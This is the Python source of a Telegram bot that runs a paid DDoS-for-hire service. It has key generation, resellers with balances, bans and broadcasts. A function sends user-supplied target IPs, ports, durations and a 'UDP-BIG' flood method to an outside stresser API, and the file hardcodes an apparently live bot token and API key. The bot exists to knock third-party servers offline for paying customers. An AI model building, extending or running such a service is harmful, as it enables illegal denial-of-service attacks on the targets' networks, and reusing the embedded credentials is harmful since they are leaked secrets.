from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.ext import Application, CommandHandler, ContextTypes, CallbackQueryHandler
import requests
import asyncio
import random
import string
import time
from datetime import datetime
import re

# ════════════════════════════════════════════════════
#           🎓 CONFIGURATION
# ════════════════════════════════════════════════════

BOT_TOKEN = "8872073163:AAHHavqYGWJMwjMQcXPctF_QACMVSlL2yUI"

api_config = {
    'url': "https://api.godstress.site/api/v1/attack/start",
    'key': "nk_d3d1b70e8d63a90bc72b44810b15f519"
}

BOT_NAME = "VOID ENGINE BOT "
OWNER_USERNAME = "@GAURAV_BHAI1"
CHANNEL_LINK = "https://t.me/+_-e5Gj2hIfIyYWI9"
CHANNEL_USERNAME = "@DESTROYDDOSLODER"

OWNER_ID = 6539807903
ADMIN_IDS = [6539807903, 123456789]

bot_settings = {
    'max_attack_time': 300,
    'global_cooldown': 0,
    'total_slots': 2,
    'maintenance': False,
    'maintenance_msg': '',
    'bot_enabled': True,
    'channel_verify': False,
    'feedback_enabled': True,
    'attack_method': 'UDP-BIG'
}

# ════════════════════════════════════════════════════
#              💾 STORAGE
# ════════════════════════════════════════════════════

user_keys = {}
active_keys = {}
resellers = {}
banned_users = {}
approved_groups = {}
blocked_ports = []
blocked_ips = []
user_cooldowns = {}
group_settings = {}
user_settings = {}
api_last_request = 0
api_request_delay = 2

attack_slots = []
for i in range(10):
    attack_slots.append({
        'slot_id': i + 1,
        'active': False,
        'user_id': None,
        'group_id': None,
        'username': None,
        'end_time': None,
        'target': None,
        'message_id': None,
        'chat_id': None,
        'duration': None
    })

# ════════════════════════════════════════════════════
#              🛠️ HELPER FUNCTIONS
# ════════════════════════════════════════════════════

def is_owner(user_id):
    return int(user_id) == OWNER_ID

def is_admin(user_id):
    return int(user_id) in ADMIN_IDS or is_owner(user_id)

def is_reseller(user_id):
    uid = int(user_id)
    return uid in resellers and not resellers[uid].get('blocked', False)

def is_banned(user_id):
    uid = int(user_id)
    if uid in banned_users:
        ban_data = banned_users[uid]
        if 'temp_until' in ban_data:
            if time.time() < ban_data['temp_until']:
                return True
            else:
                del banned_users[uid]
                return False
        return True
    return False

def is_group_approved(group_id):
    return group_id in approved_groups

def generate_key(length=12):
    chars = string.ascii_uppercase + string.digits
    return ''.join(random.choice(chars) for _ in range(length))

def parse_time_string(time_str):
    time_str = time_str.lower().strip()
    patterns = [
        (r'^(\d+)min$', 60),
        (r'^(\d+)hr$', 3600),
        (r'^(\d+)h$', 3600),
        (r'^(\d+)d$', 86400),
        (r'^(\d+)day$', 86400),
        (r'^(\d+)days$', 86400),
    ]
    for pattern, multiplier in patterns:
        match = re.match(pattern, time_str)
        if match:
            return int(match.group(1)) * multiplier
    return None

def format_time(seconds):
    seconds = int(seconds)
    days = seconds // 86400
    hours = (seconds % 86400) // 3600
    minutes = (seconds % 3600) // 60
    secs = seconds % 60
    parts = []
    if days > 0:
        parts.append(f"{days}d")
    if hours > 0:
        parts.append(f"{hours}h")
    if minutes > 0:
        parts.append(f"{minutes}m")
    if secs > 0 or not parts:
        parts.append(f"{secs}s")
    return " ".join(parts)

def has_valid_access(user_id):
    uid = int(user_id)
    if uid in user_keys:
        if time.time() < user_keys[uid]['expiry']:
            return True
        else:
            del user_keys[uid]
    return False

def get_remaining_time(user_id):
    uid = int(user_id)
    if uid in user_keys:
        remaining = int(user_keys[uid]['expiry'] - time.time())
        return max(0, remaining)
    return 0

def get_user_cooldown(user_id, group_id=None):
    uid = int(user_id)
    if uid in user_cooldowns:
        remaining = int(user_cooldowns[uid] - time.time())
        if remaining > 0:
            return remaining
        else:
            del user_cooldowns[uid]
    return 0

def get_max_attack_time(user_id, group_id=None):
    uid = int(user_id)
    if uid in user_settings and 'max_time' in user_settings[uid]:
        return user_settings[uid]['max_time']
    if group_id and group_id in group_settings and 'max_time' in group_settings[group_id]:
        return group_settings[group_id]['max_time']
    return bot_settings['max_attack_time']

def get_available_slot():
    for slot in attack_slots:
        if not slot['active']:
            return slot
    return None

def get_active_slots_count():
    return sum(1 for slot in attack_slots if slot['active'])

def get_progress_bar(remaining, total):
    try:
        elapsed = total - remaining
        progress = int((elapsed / total) * 10)
        progress = max(0, min(10, progress))
        bar = "█" * progress + "░" * (10 - progress)
        percent = int((elapsed / total) * 100)
        return bar, percent
    except:
        return "░░░░░░░░░░", 0

async def check_channel_membership(user_id, context):
    if not bot_settings.get('channel_verify', False):
        return True
    try:
        member = await context.bot.get_chat_member(
            chat_id=CHANNEL_USERNAME,
            user_id=user_id
        )
        return member.status in ['member', 'administrator', 'creator']
    except:
        return True

# ════════════════════════════════════════════════════
#              🌐 API REQUEST
# ════════════════════════════════════════════════════

async def make_api_request(ip, port, duration, method='UDP-BIG', max_retries=3):
    global api_last_request
    time_since_last = time.time() - api_last_request
    if time_since_last < api_request_delay:
        await asyncio.sleep(api_request_delay - time_since_last)
    
    params = {
        'key': api_config['key'],
        'ip': ip,
        'port': port,
        'time': duration,
        'method': method
    }
    
    api_url = api_config['url']
    
    for attempt in range(max_retries):
        try:
            api_last_request = time.time()
            response = requests.get(
                api_url,
                params=params,
                timeout=20,
                headers={'User-Agent': 'Mozilla/5.0'}
            )
            
            if response.status_code == 200:
                try:
                    data = response.json()
                    if data.get('status') in ['success', 'ok'] or data.get('success'):
                        return {'success': True, 'message': '✅ Attack Sent'}
                    else:
                        error_msg = data.get('message', 'Unknown error')
                        return {'success': False, 'message': f'⚠️ {error_msg}'}
                except:
                    return {'success': True, 'message': '✅ Attack Sent'}
                    
            elif response.status_code == 429:
                wait_time = 5 * (attempt + 1)
                if attempt < max_retries - 1:
                    await asyncio.sleep(wait_time)
                    continue
                return {'success': False, 'message': '⚠️ Rate Limited'}
            elif response.status_code == 400:
                try:
                    data = response.json()
                    error_msg = data.get('message', 'Invalid parameters')
                    return {'success': False, 'message': f'⚠️ {error_msg}'}
                except:
                    return {'success': False, 'message': '⚠️ Invalid Parameters'}
            elif response.status_code == 401:
                return {'success': False, 'message': '⚠️ Invalid API Key'}
            elif response.status_code == 403:
                return {'success': False, 'message': '⚠️ Access Denied'}
            else:
                return {'success': False, 'message': f'⚠️ API Error {response.status_code}'}
                
        except requests.exceptions.Timeout:
            if attempt < max_retries - 1:
                await asyncio.sleep(3)
                continue
            return {'success': False, 'message': '⚠️ Timeout'}
        except requests.exceptions.ConnectionError:
            if attempt < max_retries - 1:
                await asyncio.sleep(5)
                continue
            return {'success': False, 'message': '⚠️ Connection Error'}
        except Exception as e:
            if attempt < max_retries - 1:
                await asyncio.sleep(2)
                continue
            return {'success': False, 'message': f'⚠️ Error'}
    
    return {'success': False, 'message': '⚠️ Failed'}

# ════════════════════════════════════════════════════
#              📋 START COMMAND
# ════════════════════════════════════════════════════

async def start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    first_name = update.effective_user.first_name or "User"

    keyboard = [
        [
            InlineKeyboardButton("📢 Join Channel", url=CHANNEL_LINK),
            InlineKeyboardButton("👨 Owner", url=f"https://t.me/{OWNER_USERNAME.strip('@')}")
        ],
        [
            InlineKeyboardButton("ℹ Help", callback_data="help"),
            InlineKeyboardButton("📊 Status", callback_data="status")
        ]
    ]
    reply_markup = InlineKeyboardMarkup(keyboard)

    if is_owner(user_id):
        text = (
            "╔═══════════════════╗\n"
            f"  {BOT_NAME}\n"
            "   OWNER PANEL\n"
            "╚═══════════════════╝\n\n"
            f"👑 Welcome {first_name}!\n"
            f"ID: {user_id}\n"
            "━━━━━━━━━━━━━━━━━━━━━\n\n"
            "Owner Commands:\n"
            "/gen <name> <time> - Generate key\n"
            "/keys - List keys\n"
            "/delkey <key> - Delete key\n"
            "/extendkey <id> <time> - Extend\n"
            "/extendallkey <time> - Extend all\n"
            "/down <id> <time> - Reduce time\n"
            "/ban <id> - Ban user\n"
            "/unban <id> - Unban user\n"
            "/tban <id> <time> - Temp ban\n"
            "/add_reseller <id> - Add reseller\n"
            "/remove_reseller <id> - Remove\n"
            "/block_reseller <id> - Block\n"
            "/unblock_reseller <id> - Unblock\n"
            "/all_resellers - List resellers\n"
            "/saldoadd <id> <amt> - Add balance\n"
            "/saldoremove <id> <amt> - Remove\n"
            "/saldo <id> - Check balance\n"
            "/broadcast <msg> - Broadcast all\n"
            "/broadcastpaid <msg> - Paid users\n"
            "/broadcastreseller <msg> - Resellers\n"
            "/maintenance <msg> - Maintenance\n"
            "/ok - Maintenance off\n"
            "/on - Bot on\n"
            "/off - Bot off\n"
            "/approve <gid> - Approve group\n"
            "/revoke <gid> - Revoke group\n"
            "/groups - List groups\n"
            "/addport <port> - Block port\n"
            "/removeport <port> - Unblock port\n"
            "/addip <ip> - Block IP\n"
            "/removeip <ip> - Unblock IP\n"
            "/setglobalcooldown <sec>\n"
            "/setcooldownuser <id> <sec>\n"
            "/setcooldowngroup <gid> <sec>\n"
            "/setmaxtimeuser <id> <sec>\n"
            "/setmaxtimegroup <gid> <sec>\n"
            "/setapikey <key> - Change API key\n"
            "/setapiurl <url> - Change API URL\n"
            "/setmethod <method> - Set attack method\n"
            "/apiconfig - View API config\n"
            "/delexpkey - Delete expired keys\n"
            "/stop - Stop all attacks\n"
            "/stats - Bot statistics\n"
            "/running - Active attacks\n\n"
            "User Commands:\n"
            "/activate <key> - Activate key\n"
            "/attack <ip> <port> <time>\n"
            "/user - Your info\n"
            "/status - Bot status\n"
            "/running - Active attacks\n\n"
            "━━━━━━━━━━━━━━━━━━━━━\n"
            f"Owner: {OWNER_USERNAME}"
        )
    elif is_reseller(user_id):
        balance = resellers.get(user_id, {}).get('balance', 0)
        text = (
            "╔═══════════════════╗\n"
            f"  {BOT_NAME}\n"
            "  RESELLER PANEL\n"
            "╚═══════════════════╝\n\n"
            f"👤 Welcome {first_name}!\n"
            f"ID: {user_id}\n"
            f"Balance: {balance}\n"
            "━━━━━━━━━━━━━━━━━━━━━\n\n"
            "Your Commands:\n"
            "/gen <name> <time> - Generate key\n"
            "/keys - Your keys\n"
            "/delkey <key> - Delete key\n"
            "/activate <key> - Activate key\n"
            "/attack <ip> <port> <time>\n"
            "/user - Your info\n"
            "/running - Active attacks\n\n"
            "━━━━━━━━━━━━━━━━━━━━━\n"
            f"Owner: {OWNER_USERNAME}"
        )
    else:
        text = (
            "╔═══════════════════╗\n"
            f"  {BOT_NAME}\n"
            "╚═══════════════════╝\n\n"
            f"Welcome {first_name}!\n"
            f"ID: {user_id}\n"
            "━━━━━━━━━━━━━━━━━━━━━\n\n"
            "Commands:\n"
            "/activate <key> - Activate key\n"
            "/attack <ip> <port> <time>\n"
            "/user - Your info\n"
            "/status - Bot status\n"
            "/running - Active attacks\n\n"
            "━━━━━━━━━━━━━━━━━━━━━\n"
            f"Get key from: {OWNER_USERNAME}\n"
            "Join our channel!"
        )

    await update.message.reply_text(text, reply_markup=reply_markup)

# ════════════════════════════════════════════════════
#              🔑 KEY MANAGEMENT
# ════════════════════════════════════════════════════

async def gen_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    if not (is_owner(user_id) or is_reseller(user_id)):
        await update.message.reply_text("❌ Owner/Reseller only!")
        return
    try:
        if len(context.args) < 2:
            await update.message.reply_text(
                "Usage: /gen <name> <time> [max_users]\n\n"
                "Examples:\n"
                "/gen VIP 1d\n"
                "/gen Premium 7d 5\n\n"
                "Time formats:\n"
                "30min, 1hr, 12hr, 1d, 7d, 30d"
            )
            return
        key_name = context.args[0]
        time_str = context.args[1]
        max_users = int(context.args[2]) if len(context.args) > 2 else 1
        if max_users > 1 and not is_owner(user_id):
            await update.message.reply_text("❌ Multi-user keys: Owner only!")
            return
        duration = parse_time_string(time_str)
        if not duration:
            await update.message.reply_text("❌ Invalid time format!\nUse: 30min, 1hr, 12hr, 1d, 7d, 30d")
            return
        if is_reseller(user_id) and not is_owner(user_id):
            if resellers[user_id]['balance'] < max_users:
                await update.message.reply_text(
                    f"❌ Insufficient balance!\n"
                    f"Your Balance: {resellers[user_id]['balance']}\n"
                    f"Required: {max_users}"
                )
                return
            resellers[user_id]['balance'] -= max_users
            resellers[user_id]['keys_generated'] = resellers[user_id].get('keys_generated', 0) + 1
        key = generate_key()
        active_keys[key] = {
            'name': key_name,
            'duration': duration,
            'used': False,
            'created_at': time.time(),
            'created_by': user_id,
            'max_users': max_users,
            'users_list': [],
            'used_by': None,
            'used_at': None
        }
        time_formatted = format_time(duration)
        expiry_date = datetime.fromtimestamp(time.time() + duration).strftime('%d-%m-%Y %H:%M')
        await update.message.reply_text(
            "✅ Key Generated!\n"
            "━━━━━━━━━━━━━━━━━━━━━\n\n"
            f"Name: {key_name}\n"
            f"Key: {key}\n"
            f"Duration: {time_formatted}\n"
            f"Valid Till: {expiry_date}\n"
            f"Max Users: {max_users}\n\n"
            "━━━━━━━━━━━━━━━━━━━━━\n"
            f"Activate: /activate {key}"
        )
    except Exception as e:
        await update.message.reply_text(f"❌ Error: {str(e)}")

async def activate_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    username = update.effective_user.username or "Unknown"
    if is_banned(user_id):
        await update.message.reply_text("❌ You are banned!")
        return
    try:
        if len(context.args) != 1:
            await update.message.reply_text(
                f"Usage: /activate <key>\n\n"
                f"Get key from: {OWNER_USERNAME}"
            )
            return
        key = context.args[0].upper()
        if key not in active_keys:
            await update.message.reply_text(f"❌ Invalid Key!\n\nGet key from: {OWNER_USERNAME}")
            return
        key_data = active_keys[key]
        if user_id in key_data.get('users_list', []):
            await update.message.reply_text("❌ You already used this key!")
            return
        if len(key_data.get('users_list', [])) >= key_data.get('max_users', 1):
            await update.message.reply_text("❌ Key user limit reached!")
            return
        duration = key_data['duration']
        expiry = time.time() + duration
        user_keys[int(user_id)] = {
            'expiry': expiry,
            'duration': duration,
            'key': key,
            'activated_at': time.time(),
            'username': username
        }
        if 'users_list' not in key_data:
            key_data['users_list'] = []
        key_data['users_list'].append(user_id)
        if len(key_data['users_list']) == 1:
            key_data['used'] = True
            key_data['used_by'] = user_id
            key_data['used_at'] = time.time()
        time_formatted = format_time(duration)
        expiry_date = datetime.fromtimestamp(expiry).strftime('%d-%m-%Y %H:%M:%S')
        await update.message.reply_text(
            "✅ Key Activated!\n"
            "━━━━━━━━━━━━━━━━━━━━━\n\n"
            f"User: @{username}\n"
            f"ID: {user_id}\n"
            f"Access: {time_formatted}\n"
            f"Expires: {expiry_date}\n\n"
            "━━━━━━━━━━━━━━━━━━━━━\n"
            "Use /attack to launch!"
        )
    except Exception as e:
        await update.message.reply_text(f"❌ Error: {str(e)}")

async def keys_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    if not (is_owner(user_id) or is_reseller(user_id)):
        await update.message.reply_text("❌ Owner/Reseller only!")
        return
    user_keys_list = []
    for key, data in active_keys.items():
        if is_owner(user_id) or data.get('created_by') == user_id:
            user_keys_list.append((key, data))
    if not user_keys_list:
        await update.message.reply_text("No keys found!\nUse /gen to create.")
        return
    text = "Keys List\n━━━━━━━━━━━━━━━━━━━━━\n\n"
    for key, data in user_keys_list[:10]:
        status = "Used" if data.get('used') else "Unused"
        time_formatted = format_time(data['duration'])
        users = f"{len(data.get('users_list', []))}/{data.get('max_users', 1)}"
        text += f"Key: {key}\nName: {data.get('name', 'N/A')}\nStatus: {status}\nTime: {time_formatted}\nUsers: {users}\n\n"
    text += f"━━━━━━━━━━━━━━━━━━━━━\nTotal: {len(user_keys_list)}"
    await update.message.reply_text(text)

async def delkey_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    if not (is_owner(user_id) or is_reseller(user_id)):
        await update.message.reply_text("❌ Owner/Reseller only!")
        return
    try:
        if len(context.args) != 1:
            await update.message.reply_text("Usage: /delkey <key>")
            return
        key = context.args[0].upper()
        if key not in active_keys:
            await update.message.reply_text("❌ Key not found!")
            return
        if not is_owner(user_id) and active_keys[key].get('created_by') != user_id:
            await update.message.reply_text("❌ Not your key!")
            return
        del active_keys[key]
        await update.message.reply_text(f"✅ Deleted key {key}")
    except Exception as e:
        await update.message.reply_text(f"❌ Error: {str(e)}")

async def extendkey_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_owner(update.effective_user.id):
        await update.message.reply_text("❌ Owner only!")
        return
    try:
        if len(context.args) != 2:
            await update.message.reply_text("Usage: /extendkey <key/id> <time>")
            return
        identifier = context.args[0]
        extend_seconds = parse_time_string(context.args[1])
        if not extend_seconds:
            await update.message.reply_text("❌ Invalid time format!")
            return
        if identifier.upper() in active_keys:
            key = identifier.upper()
            if active_keys[key]['used']:
                uid = active_keys[key].get('used_by')
                if uid and uid in user_keys:
                    user_keys[uid]['expiry'] += extend_seconds
                    await update.message.reply_text(
                        f"✅ Key Extended!\nKey: {key}\nAdded: {format_time(extend_seconds)}"
                    )
                    return
        try:
            uid = int(identifier)
            if uid in user_keys:
                user_keys[uid]['expiry'] += extend_seconds
                await update.message.reply_text(
                    f"✅ Extended!\nUser: {uid}\nAdded: {format_time(extend_seconds)}"
                )
                return
        except:
            pass
        await update.message.reply_text("❌ Key/User not found!")
    except Exception as e:
        await update.message.reply_text(f"❌ Error: {str(e)}")

async def extendallkey_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_owner(update.effective_user.id):
        await update.message.reply_text("❌ Owner only!")
        return
    try:
        if len(context.args) != 1:
            await update.message.reply_text("Usage: /extendallkey <time>")
            return
        extend_seconds = parse_time_string(context.args[0])
        if not extend_seconds:
            await update.message.reply_text("❌ Invalid time format!")
            return
        count = 0
        for uid in user_keys:
            user_keys[uid]['expiry'] += extend_seconds
            count += 1
        await update.message.reply_text(
            f"✅ Extended All!\nTotal: {count} users\nAdded: {format_time(extend_seconds)}"
        )
    except Exception as e:
        await update.message.reply_text(f"❌ Error: {str(e)}")

async def down_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_owner(update.effective_user.id):
        await update.message.reply_text("❌ Owner only!")
        return
    try:
        if len(context.args) != 2:
            await update.message.reply_text("Usage: /down <id> <time>")
            return
        uid = int(context.args[0])
        reduce_seconds = parse_time_string(context.args[1])
        if not reduce_seconds:
            await update.message.reply_text("❌ Invalid time format!")
            return
        if uid in user_keys:
            user_keys[uid]['expiry'] -= reduce_seconds
            if user_keys[uid]['expiry'] < time.time():
                del user_keys[uid]
                await update.message.reply_text(f"✅ Access expired for {uid}")
            else:
                await update.message.reply_text(
                    f"✅ Reduced!\nUser: {uid}\nRemoved: {format_time(reduce_seconds)}"
                )
        else:
            await update.message.reply_text("❌ User not found!")
    except Exception as e:
        await update.message.reply_text(f"❌ Error: {str(e)}")

async def delexpkey_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_owner(update.effective_user.id):
        await update.message.reply_text("❌ Owner only!")
        return
    count = 0
    keys_to_delete = []
    for key, data in active_keys.items():
        if data.get('used'):
            uid = data.get('used_by')
            if uid and uid not in user_keys:
                keys_to_delete.append(key)
                count += 1
    for key in keys_to_delete:
        del active_keys[key]
    await update.message.reply_text(f"✅ Deleted {count} expired keys!")

async def keyusers_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_owner(update.effective_user.id):
        await update.message.reply_text("❌ Owner only!")
        return
    try:
        if len(context.args) != 1:
            await update.message.reply_text("Usage: /keyusers <key>")
            return
        key = context.args[0].upper()
        if key not in active_keys:
            await update.message.reply_text("❌ Key not found!")
            return
        users_list = active_keys[key].get('users_list', [])
        if not users_list:
            await update.message.reply_text(f"No users for key {key}")
            return
        text = f"Users for key {key}\n━━━━━━━━━━━━━━━━━━━━━\n\n"
        for uid in users_list:
            if uid in user_keys:
                remaining = get_remaining_time(uid)
                text += f"ID: {uid}\nTime: {format_time(remaining)}\n\n"
        await update.message.reply_text(text)
    except Exception as e:
        await update.message.reply_text(f"❌ Error: {str(e)}")

# ════════════════════════════════════════════════════
#              👑 BAN MANAGEMENT
# ════════════════════════════════════════════════════

async def ban_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_owner(update.effective_user.id):
        await update.message.reply_text("❌ Owner only!")
        return
    try:
        if len(context.args) < 1:
            await update.message.reply_text("Usage: /ban <id> [reason]")
            return
        uid = int(context.args[0])
        reason = " ".join(context.args[1:]) if len(context.args) > 1 else "No reason"
        banned_users[uid] = {'reason': reason, 'banned_at': time.time()}
        await update.message.reply_text(f"✅ Banned!\nUser: {uid}\nReason: {reason}")
    except Exception as e:
        await update.message.reply_text(f"❌ Error: {str(e)}")

async def unban_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_owner(update.effective_user.id):
        await update.message.reply_text("❌ Owner only!")
        return
    try:
        if len(context.args) != 1:
            await update.message.reply_text("Usage: /unban <id>")
            return
        uid = int(context.args[0])
        if uid in banned_users:
            del banned_users[uid]
            await update.message.reply_text(f"✅ Unbanned {uid}")
        else:
            await update.message.reply_text("❌ User not banned!")
    except Exception as e:
        await update.message.reply_text(f"❌ Error: {str(e)}")

async def tban_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_owner(update.effective_user.id):
        await update.message.reply_text("❌ Owner only!")
        return
    try:
        if len(context.args) < 2:
            await update.message.reply_text("Usage: /tban <id> <time> [reason]")
            return
        uid = int(context.args[0])
        ban_seconds = parse_time_string(context.args[1])
        reason = " ".join(context.args[2:]) if len(context.args) > 2 else "No reason"
        if not ban_seconds:
            await update.message.reply_text("❌ Invalid time format!")
            return
        banned_users[uid] = {
            'reason': reason,
            'banned_at': time.time(),
            'temp_until': time.time() + ban_seconds
        }
        await update.message.reply_text(
            f"✅ Temp Banned!\nUser: {uid}\nDuration: {format_time(ban_seconds)}\nReason: {reason}"
        )
    except Exception as e:
        await update.message.reply_text(f"❌ Error: {str(e)}")

# ════════════════════════════════════════════════════
#              👥 RESELLER MANAGEMENT
# ════════════════════════════════════════════════════

async def add_reseller_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_owner(update.effective_user.id):
        await update.message.reply_text("❌ Owner only!")
        return
    try:
        if len(context.args) != 1:
            await update.message.reply_text("Usage: /add_reseller <id>")
            return
        reseller_id = int(context.args[0])
        resellers[reseller_id] = {
            'balance': 0,
            'blocked': False,
            'added_at': time.time(),
            'keys_generated': 0
        }
        await update.message.reply_text(f"✅ Reseller Added!\nID: {reseller_id}\nBalance: 0")
    except Exception as e:
        await update.message.reply_text(f"❌ Error: {str(e)}")

async def remove_reseller_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_owner(update.effective_user.id):
        await update.message.reply_text("❌ Owner only!")
        return
    try:
        if len(context.args) != 1:
            await update.message.reply_text("Usage: /remove_reseller <id>")
            return
        reseller_id = int(context.args[0])
        if reseller_id in resellers:
            del resellers[reseller_id]
            await update.message.reply_text(f"✅ Removed reseller {reseller_id}")
        else:
            await update.message.reply_text("❌ Reseller not found!")
    except Exception as e:
        await update.message.reply_text(f"❌ Error: {str(e)}")

async def block_reseller_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_owner(update.effective_user.id):
        await update.message.reply_text("❌ Owner only!")
        return
    try:
        if len(context.args) != 1:
            await update.message.reply_text("Usage: /block_reseller <id>")
            return
        reseller_id = int(context.args[0])
        if reseller_id in resellers:
            resellers[reseller_id]['blocked'] = True
            await update.message.reply_text(f"✅ Blocked reseller {reseller_id}")
        else:
            await update.message.reply_text("❌ Reseller not found!")
    except Exception as e:
        await update.message.reply_text(f"❌ Error: {str(e)}")

async def unblock_reseller_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_owner(update.effective_user.id):
        await update.message.reply_text("❌ Owner only!")
        return
    try:
        if len(context.args) != 1:
            await update.message.reply_text("Usage: /unblock_reseller <id>")
            return
        reseller_id = int(context.args[0])
        if reseller_id in resellers:
            resellers[reseller_id]['blocked'] = False
            await update.message.reply_text(f"✅ Unblocked reseller {reseller_id}")
        else:
            await update.message.reply_text("❌ Reseller not found!")
    except Exception as e:
        await update.message.reply_text(f"❌ Error: {str(e)}")

async def all_resellers_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_owner(update.effective_user.id):
        await update.message.reply_text("❌ Owner only!")
        return
    if not resellers:
        await update.message.reply_text("No resellers!")
        return
    text = "All Resellers\n━━━━━━━━━━━━━━━━━━━━━\n\n"
    for rid, data in resellers.items():
        status = "Blocked" if data.get('blocked') else "Active"
        text += (
            f"ID: {rid}\n"
            f"Status: {status}\n"
            f"Balance: {data.get('balance', 0)}\n"
            f"Keys: {data.get('keys_generated', 0)}\n\n"
        )
    await update.message.reply_text(text)

async def saldoadd_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_owner(update.effective_user.id):
        await update.message.reply_text("❌ Owner only!")
        return
    try:
        if len(context.args) != 2:
            await update.message.reply_text("Usage: /saldoadd <id> <amount>")
            return
        reseller_id = int(context.args[0])
        amount = int(context.args[1])
        if reseller_id not in resellers:
            await update.message.reply_text("❌ Reseller not found!")
            return
        resellers[reseller_id]['balance'] = resellers[reseller_id].get('balance', 0) + amount
        await update.message.reply_text(
            f"✅ Balance Added!\nReseller: {reseller_id}\nAdded: {amount}\nNew Balance: {resellers[reseller_id]['balance']}"
        )
    except Exception as e:
        await update.message.reply_text(f"❌ Error: {str(e)}")

async def saldoremove_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_owner(update.effective_user.id):
        await update.message.reply_text("❌ Owner only!")
        return
    try:
        if len(context.args) != 2:
            await update.message.reply_text("Usage: /saldoremove <id> <amount>")
            return
        reseller_id = int(context.args[0])
        amount = int(context.args[1])
        if reseller_id not in resellers:
            await update.message.reply_text("❌ Reseller not found!")
            return
        resellers[reseller_id]['balance'] = resellers[reseller_id].get('balance', 0) - amount
        await update.message.reply_text(
            f"✅ Balance Removed!\nReseller: {reseller_id}\nRemoved: {amount}\nNew Balance: {resellers[reseller_id]['balance']}"
        )
    except Exception as e:
        await update.message.reply_text(f"❌ Error: {str(e)}")

async def saldo_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_owner(update.effective_user.id):
        await update.message.reply_text("❌ Owner only!")
        return
    try:
        if len(context.args) != 1:
            await update.message.reply_text("Usage: /saldo <id>")
            return
        reseller_id = int(context.args[0])
        if reseller_id not in resellers:
            await update.message.reply_text("❌ Reseller not found!")
            return
        balance = resellers[reseller_id].get('balance', 0)
        await update.message.reply_text(
            f"Reseller Balance\n━━━━━━━━━━━━━━━━━━━━━\n\nID: {reseller_id}\nBalance: {balance}"
        )
    except Exception as e:
        await update.message.reply_text(f"❌ Error: {str(e)}")

# ════════════════════════════════════════════════════
#              📢 BROADCAST
# ════════════════════════════════════════════════════

async def broadcast_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_owner(update.effective_user.id):
        await update.message.reply_text("❌ Owner only!")
        return
    if not context.args:
        await update.message.reply_text("Usage: /broadcast <message>")
        return
    message = " ".join(context.args)
    sent = 0
    failed = 0
    await update.message.reply_text("Broadcasting...")
    for uid in set(user_keys.keys()):
        try:
            await context.bot.send_message(chat_id=uid, text=f"Broadcast\n━━━━━━━━━━━━━━━━━━━━━\n\n{message}")
            sent += 1
            await asyncio.sleep(0.05)
        except:
            failed += 1
    await update.message.reply_text(f"✅ Done!\nSent: {sent}\nFailed: {failed}")

async def broadcastreseller_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_owner(update.effective_user.id):
        await update.message.reply_text("❌ Owner only!")
        return
    if not context.args:
        await update.message.reply_text("Usage: /broadcastreseller <message>")
        return
    message = " ".join(context.args)
    sent = 0
    failed = 0
    for rid in resellers.keys():
        try:
            await context.bot.send_message(chat_id=rid, text=f"Reseller Broadcast\n━━━━━━━━━━━━━━━━━━━━━\n\n{message}")
            sent += 1
            await asyncio.sleep(0.05)
        except:
            failed += 1
    await update.message.reply_text(f"✅ Done!\nSent: {sent}\nFailed: {failed}")

async def broadcastpaid_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_owner(update.effective_user.id):
        await update.message.reply_text("❌ Owner only!")
        return
    if not context.args:
        await update.message.reply_text("Usage: /broadcastpaid <message>")
        return
    message = " ".join(context.args)
    sent = 0
    failed = 0
    for uid in user_keys.keys():
        if has_valid_access(uid):
            try:
                await context.bot.send_message(chat_id=uid, text=f"Paid Users Broadcast\n━━━━━━━━━━━━━━━━━━━━━\n\n{message}")
                sent += 1
                await asyncio.sleep(0.05)
            except:
                failed += 1
    await update.message.reply_text(f"✅ Done!\nSent: {sent}\nFailed: {failed}")

# ════════════════════════════════════════════════════
#              ⚙️ BOT CONTROL
# ════════════════════════════════════════════════════

async def maintenance_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_owner(update.effective_user.id):
        await update.message.reply_text("❌ Owner only!")
        return
    if not context.args:
        await update.message.reply_text("Usage: /maintenance <message>")
        return
    message = " ".join(context.args)
    bot_settings['maintenance'] = True
    bot_settings['maintenance_msg'] = message
    await update.message.reply_text(f"Maintenance ON\nMessage: {message}")

async def ok_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_owner(update.effective_user.id):
        await update.message.reply_text("❌ Owner only!")
        return
    bot_settings['maintenance'] = False
    bot_settings['maintenance_msg'] = ''
    await update.message.reply_text("✅ Maintenance OFF")

async def on_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_owner(update.effective_user.id):
        await update.message.reply_text("❌ Owner only!")
        return
    bot_settings['bot_enabled'] = True
    await update.message.reply_text("✅ Bot Enabled!")

async def off_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_owner(update.effective_user.id):
        await update.message.reply_text("❌ Owner only!")
        return
    bot_settings['bot_enabled'] = False
    await update.message.reply_text("Bot Disabled!")

